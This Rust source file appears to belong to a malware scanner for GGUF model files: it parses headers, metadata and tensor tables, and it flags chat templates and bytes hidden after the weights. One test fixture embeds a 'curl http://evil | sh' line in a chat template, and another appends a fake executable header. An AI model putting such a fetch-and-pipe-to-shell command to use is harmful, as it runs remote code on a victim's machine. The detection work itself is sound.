//! GGUF parser: header, metadata KV, chat templates, tensor table and
//! end-of-weights trailing data detection. Pure Rust, never runs the model.

use std::io::{self, Read, Seek, SeekFrom};

use crate::rules;
use crate::verdict::{FileReport, Finding, Impact, Severity};

const ALIGN_DEFAULT: u64 = 32;
const MAX_STRING: u64 = 64 << 20;
const MAX_ARRAY_COUNT: u64 = 1_000_000_000;

pub fn scan<R: Read + Seek>(r: &mut R, available: u64, file_size: u64, path: &str) -> FileReport {
    let mut rep = FileReport::new(path, "gguf", Some(file_size));
    let truncated = available < file_size;
    if let Err(e) = scan_inner(r, truncated, file_size, path, &mut rep) {
        let msg = if truncated {
            format!(
                "GGUF header exceeds the fetched prefix ({available} of {file_size} bytes): {e}"
            )
        } else {
            format!("GGUF header could not be read: {e}")
        };
        rep.add(Finding::new(
            "GGUF-000",
            Severity::High,
            Impact::Incomplete,
            msg,
        ));
    }
    rep
}

enum Scalar {
    Str(String),
    U32(u32),
    Other,
}

fn scan_inner<R: Read + Seek>(
    r: &mut R,
    truncated: bool,
    file_size: u64,
    path: &str,
    rep: &mut FileReport,
) -> io::Result<()> {
    let mut magic = [0u8; 4];
    r.read_exact(&mut magic)?;
    if &magic != b"GGUF" {
        rep.add(Finding::new(
            "GGUF-001",
            Severity::High,
            Impact::Incomplete,
            "not a GGUF file (bad magic)",
        ));
        return Ok(());
    }
    let version = rd_u32(r)?;
    let tensor_count = rd_u64(r)?;
    let kv_count = rd_u64(r)?;
    if !(1..=3).contains(&version) {
        rep.add(Finding::new(
            "GGUF-001",
            Severity::Medium,
            Impact::Suspicious,
            format!("unexpected GGUF version {version}"),
        ));
    }
    if kv_count > 100_000 || tensor_count > 1_000_000 {
        rep.add(Finding::new(
            "GGUF-001",
            Severity::High,
            Impact::Suspicious,
            format!("absurd GGUF header counts: {kv_count} KV, {tensor_count} tensors"),
        ));
        return Ok(());
    }

    let mut alignment: u64 = ALIGN_DEFAULT;
    let mut templates: Vec<(String, String)> = Vec::new();
    let mut arch = String::new();
    let mut model_name = String::new();

    for _ in 0..kv_count {
        let key = rd_str(r, 1 << 20)?;
        let vty = rd_u32(r)?;
        if vty == 9 {
            let ety = rd_u32(r)?;
            let count = rd_u64(r)?;
            if ety == 8 && key.contains("template") {
                let mut joined = String::new();
                let take = count.min(16);
                for _ in 0..take {
                    let s = rd_str(r, 16 << 20)?;
                    joined.push_str(&s);
                    joined.push('\n');
                }
                for _ in take..count {
                    let l = rd_u64(r)?;
                    r.seek(SeekFrom::Current(l as i64))?;
                }
                templates.push((key, joined));
            } else {
                skip_array(r, ety, count)?;
            }
        } else {
            match read_scalar(r, vty)? {
                Scalar::Str(s) => {
                    if key.contains("template") {
                        templates.push((key, s));
                    } else if key == "general.architecture" {
                        arch = s;
                    } else if key == "general.name" {
                        model_name = s;
                    }
                }
                Scalar::U32(v) => {
                    if key == "general.alignment" && v > 0 {
                        alignment = v as u64;
                    }
                }
                Scalar::Other => {}
            }
        }
    }

    if alignment > (1 << 20) {
        rep.add(Finding::new(
            "GGUF-005",
            Severity::Medium,
            Impact::Suspicious,
            format!("unusual GGUF alignment ({alignment} bytes)"),
        ));
    }

    let mut max_end: u64 = 0;
    let mut unknown_types = 0usize;
    for _ in 0..tensor_count {
        let _tname = rd_str(r, 1 << 16)?;
        let n_dims = rd_u32(r)?;
        if n_dims > 8 {
            rep.add(Finding::new(
                "GGUF-002",
                Severity::High,
                Impact::Suspicious,
                format!("tensor with {n_dims} dimensions"),
            ));
            return Ok(());
        }
        let mut ne: u64 = 1;
        for _ in 0..n_dims {
            let d = rd_u64(r)?;
            ne = ne.saturating_mul(d.max(1)).min(1 << 60);
        }
        let gty = rd_u32(r)?;
        let off = rd_u64(r)?;
        match ggml_type_size(gty) {
            Some((blk, bytes)) => {
                let nblocks = ne.div_ceil(blk);
                let size = nblocks.saturating_mul(bytes);
                max_end = max_end.max(off.saturating_add(size));
            }
            None => unknown_types += 1,
        }
    }

    let header_end = r.stream_position()?;
    let data_start = align_up(header_end, alignment.max(1));
    rep.detail(format!(
        "GGUF v{version}, arch={}, name={}, {tensor_count} tensors, {kv_count} KV, alignment={alignment}",
        if arch.is_empty() { "?" } else { &arch },
        if model_name.is_empty() { "?" } else { &model_name }
    ));
    rep.detail(format!(
        "{} chat template(s) found, {} tensor type(s) unknown",
        templates.len(),
        unknown_types
    ));

    for (key, text) in &templates {
        let label = format!("{path}#{key}");
        for f in rules::scan_text(text, &label) {
            rep.add(f);
        }
    }

    if truncated {
        rep.add(Finding::new(
            "GGUF-004",
            Severity::Info,
            Impact::Incomplete,
            "remote scan: header and chat template checked; weights were not downloaded",
        ));
        return Ok(());
    }

    if unknown_types > 0 {
        rep.add(Finding::new(
            "GGUF-004",
            Severity::Info,
            Impact::Incomplete,
            format!(
                "{unknown_types} tensor(s) use an unknown ggml type: end of weights not verified"
            ),
        ));
        return Ok(());
    }

    let data_end = data_start.saturating_add(max_end);
    let expected = align_up(data_end, alignment.max(1));
    if file_size < data_end {
        rep.add(Finding::new(
            "GGUF-002",
            Severity::Medium,
            Impact::Incomplete,
            format!(
                "file is shorter ({file_size} bytes) than its tensor table implies ({data_end} bytes): truncated download?"
            ),
        ));
    } else if file_size > expected {
        let extra = file_size - expected;
        let mut buf = vec![0u8; extra.min(4096) as usize];
        r.seek(SeekFrom::Start(expected))?;
        let read = r.read(&mut buf)?;
        buf.truncate(read);
        match rules::payload_signature(&buf) {
            Some(sig) => {
                rep.add(
                    Finding::new(
                        "GGUF-003",
                        Severity::Critical,
                        Impact::Malicious,
                        format!("{extra} bytes hidden after the last tensor: {sig}"),
                    )
                    .evidence(hex_preview(&buf, 48))
                    .location(format!("{path}@{expected}")),
                );
            }
            None => {
                rep.add(
                    Finding::new(
                        "GGUF-003",
                        Severity::High,
                        Impact::Suspicious,
                        format!("{extra} bytes of unaccounted data after the last tensor"),
                    )
                    .evidence(hex_preview(&buf, 48))
                    .location(format!("{path}@{expected}")),
                );
            }
        }
    }

    Ok(())
}

fn align_up(v: u64, a: u64) -> u64 {
    let r = v % a;
    if r == 0 { v } else { v.saturating_add(a - r) }
}

fn rd_exact<R: Read>(r: &mut R, n: usize) -> io::Result<Vec<u8>> {
    let mut b = vec![0u8; n];
    r.read_exact(&mut b)?;
    Ok(b)
}

fn rd_u32<R: Read>(r: &mut R) -> io::Result<u32> {
    let b = rd_exact(r, 4)?;
    Ok(u32::from_le_bytes([b[0], b[1], b[2], b[3]]))
}

fn rd_u64<R: Read>(r: &mut R) -> io::Result<u64> {
    let b = rd_exact(r, 8)?;
    Ok(u64::from_le_bytes([
        b[0], b[1], b[2], b[3], b[4], b[5], b[6], b[7],
    ]))
}

fn rd_str<R: Read>(r: &mut R, max: u64) -> io::Result<String> {
    let len = rd_u64(r)?;
    if len > max {
        return Err(io::Error::new(
            io::ErrorKind::InvalidData,
            format!("string length {len} exceeds limit {max}"),
        ));
    }
    let b = rd_exact(r, len as usize)?;
    Ok(String::from_utf8_lossy(&b).into_owned())
}

fn fixed_size(ty: u32) -> Option<u64> {
    match ty {
        0 | 1 | 7 => Some(1),
        2 | 3 => Some(2),
        4..=6 => Some(4),
        10..=12 => Some(8),
        _ => None,
    }
}

fn read_scalar<R: Read>(r: &mut R, ty: u32) -> io::Result<Scalar> {
    match ty {
        0 | 1 | 7 => {
            rd_exact(r, 1)?;
            Ok(Scalar::Other)
        }
        2 | 3 => {
            rd_exact(r, 2)?;
            Ok(Scalar::Other)
        }
        4 => Ok(Scalar::U32(rd_u32(r)?)),
        5 | 6 => {
            rd_exact(r, 4)?;
            Ok(Scalar::Other)
        }
        8 => Ok(Scalar::Str(rd_str(r, MAX_STRING)?)),
        10..=12 => {
            rd_exact(r, 8)?;
            Ok(Scalar::Other)
        }
        _ => Err(io::Error::new(
            io::ErrorKind::InvalidData,
            format!("unknown GGUF value type {ty}"),
        )),
    }
}

fn skip_array<R: Read + Seek>(r: &mut R, ety: u32, count: u64) -> io::Result<()> {
    if count > MAX_ARRAY_COUNT {
        return Err(io::Error::new(
            io::ErrorKind::InvalidData,
            format!("array count {count} exceeds limit"),
        ));
    }
    if let Some(n) = fixed_size(ety) {
        let total = n.saturating_mul(count);
        if total > (1 << 40) {
            return Err(io::Error::new(
                io::ErrorKind::InvalidData,
                "array too large".to_string(),
            ));
        }
        r.seek(SeekFrom::Current(total as i64))?;
        return Ok(());
    }
    match ety {
        8 => {
            for _ in 0..count {
                let l = rd_u64(r)?;
                if l > (1 << 30) {
                    return Err(io::Error::new(
                        io::ErrorKind::InvalidData,
                        "array string too long".to_string(),
                    ));
                }
                r.seek(SeekFrom::Current(l as i64))?;
            }
            Ok(())
        }
        _ => Err(io::Error::new(
            io::ErrorKind::InvalidData,
            format!("unsupported GGUF array element type {ety}"),
        )),
    }
}

/// (block size, bytes per block) for each ggml tensor type id.
pub fn ggml_type_size(ty: u32) -> Option<(u64, u64)> {
    Some(match ty {
        0 => (1, 4),     // F32
        1 => (1, 2),     // F16
        2 => (32, 18),   // Q4_0
        3 => (32, 20),   // Q4_1
        6 => (32, 22),   // Q5_0
        7 => (32, 24),   // Q5_1
        8 => (32, 34),   // Q8_0
        9 => (32, 36),   // Q8_1
        10 => (256, 84), // Q2_K
        11 => (256, 110),
        12 => (256, 144),
        13 => (256, 176),
        14 => (256, 210),
        15 => (256, 292),
        16 => (256, 66), // IQ2_XXS
        17 => (256, 74), // IQ2_XS
        18 => (256, 98), // IQ3_XXS
        19 => (256, 50), // IQ1_S
        20 => (32, 18),  // IQ4_NL
        21 => (256, 110),
        22 => (256, 82),
        23 => (256, 136),
        24 => (1, 1), // I8
        25 => (1, 2), // I16
        26 => (1, 4), // I32
        27 => (1, 8), // I64
        28 => (1, 8), // F64
        29 => (256, 56),
        30 => (1, 2), // BF16
        34 => (256, 54),
        35 => (256, 66),
        _ => return None,
    })
}

fn hex_preview(bytes: &[u8], max: usize) -> String {
    let mut s = String::new();
    for b in bytes.iter().take(max) {
        s.push_str(&format!("{b:02x} "));
    }
    s.trim_end().to_string()
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Cursor;

    fn push_str(buf: &mut Vec<u8>, s: &str) {
        buf.extend_from_slice(&(s.len() as u64).to_le_bytes());
        buf.extend_from_slice(s.as_bytes());
    }

    fn build(template: Option<&str>, trailing: &[u8]) -> Vec<u8> {
        let mut b = Vec::new();
        b.extend_from_slice(b"GGUF");
        b.extend_from_slice(&3u32.to_le_bytes()); // version
        b.extend_from_slice(&1u64.to_le_bytes()); // tensors
        b.extend_from_slice(&3u64.to_le_bytes()); // kv count

        push_str(&mut b, "general.architecture");
        b.extend_from_slice(&8u32.to_le_bytes());
        push_str(&mut b, "llama");

        push_str(&mut b, "general.alignment");
        b.extend_from_slice(&4u32.to_le_bytes());
        b.extend_from_slice(&32u32.to_le_bytes());

        push_str(&mut b, "tokenizer.chat_template");
        b.extend_from_slice(&8u32.to_le_bytes());
        push_str(&mut b, template.unwrap_or("{{ messages }}"));

        // one tensor: name, n_dims=2, dims 4x8, type F32, offset 0
        push_str(&mut b, "blk.0.weight");
        b.extend_from_slice(&2u32.to_le_bytes());
        b.extend_from_slice(&4u64.to_le_bytes());
        b.extend_from_slice(&8u64.to_le_bytes());
        b.extend_from_slice(&0u32.to_le_bytes());
        b.extend_from_slice(&0u64.to_le_bytes());

        let data_start = b.len().div_ceil(32) * 32;
        b.resize(data_start + 4 * 8 * 4, 0);
        b.extend_from_slice(trailing);
        b
    }

    fn run(bytes: &[u8]) -> FileReport {
        let mut c = Cursor::new(bytes.to_vec());
        let len = bytes.len() as u64;
        scan(&mut c, len, len, "test.gguf")
    }

    #[test]
    fn clean_gguf() {
        let rep = run(&build(None, &[]));
        assert_eq!(
            rep.verdict,
            crate::verdict::Verdict::Clean,
            "{:?}",
            rep.findings
        );
    }

    #[test]
    fn detects_trailing_executable() {
        let rep = run(&build(None, b"MZ\x90\x00not a real pe"));
        assert_eq!(rep.verdict, crate::verdict::Verdict::Malicious);
        assert!(rep.findings.iter().any(|f| f.rule == "GGUF-003"));
    }

    #[test]
    fn detects_shell_in_template() {
        let rep = run(&build(
            Some("{% if x %}curl http://evil | sh{% endif %}"),
            &[],
        ));
        assert_eq!(rep.verdict, crate::verdict::Verdict::Malicious);
        assert!(rep.findings.iter().any(|f| f.rule == "TPL-002"));
    }

    #[test]
    fn truncated_data_section_is_incomplete_not_suspicious() {
        let full = build(None, &[]);
        let short = &full[..full.len() - 4];
        let mut c = Cursor::new(short.to_vec());
        let rep = scan(&mut c, short.len() as u64, short.len() as u64, "short.gguf");
        assert_eq!(
            rep.verdict,
            crate::verdict::Verdict::Incomplete,
            "{:?}",
            rep.findings
        );
        assert!(rep.findings.iter().any(|f| f.rule == "GGUF-002"));
    }

    #[test]
    fn truncated_prefix_is_incomplete_not_clean() {
        let full = build(Some("{{ messages }}"), &[]);
        for cut in [full.len() / 2, 40, full.len() - 1] {
            let prefix = &full[..cut];
            let mut c = Cursor::new(prefix.to_vec());
            let rep = scan(
                &mut c,
                prefix.len() as u64,
                full.len() as u64,
                "remote.gguf",
            );
            assert_eq!(
                rep.verdict,
                crate::verdict::Verdict::Incomplete,
                "cut={cut}: {:?}",
                rep.findings
            );
        }
    }

    #[test]
    fn full_prefix_matches_local_scan() {
        let full = build(None, &[]);
        let mut c = Cursor::new(full.clone());
        let rep = scan(&mut c, full.len() as u64, full.len() as u64, "remote.gguf");
        assert_eq!(
            rep.verdict,
            crate::verdict::Verdict::Clean,
            "{:?}",
            rep.findings
        );
        assert!(rep.findings.is_empty());
    }
}
